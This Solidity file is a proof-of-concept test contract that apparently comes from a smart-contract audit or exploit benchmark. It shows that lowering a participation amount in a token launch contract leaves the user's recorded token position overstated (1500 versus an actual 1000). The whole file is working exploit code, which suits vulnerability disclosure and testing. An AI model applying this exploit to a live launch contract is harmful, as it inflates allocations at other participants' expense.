// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_39_L00_r1 is ExhibitHarness {
    bytes32 private gid;
    bytes32 private uid;
    address private attacker;

    function exploit() internal override {
        attacker = user1;
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        gid = keccak256("exploit-group");
        uid = keccak256("exploit-user");

        _createGroup();
        _participate();
        _update();

        uint256 pos = launch.getUserTokensByLaunchGroup(gid, uid);
        assertEq(pos, 1500e18, "overstated token position");
        assertEq(launch.getParticipationInfo(keccak256("p2")).tokenAmount, 1000e18, "actual token amount");
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(gid, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            launchParticipationId: keccak256("p1"),
            userId: uid,
            userAddress: attacker,
            tokenAmount: 2000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 amount = _getCurrencyAmount(gid, address(currency), req.tokenAmount);
        vm.startPrank(attacker);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            prevLaunchParticipationId: keccak256("p1"),
            newLaunchParticipationId: keccak256("p2"),
            userId: uid,
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }
}
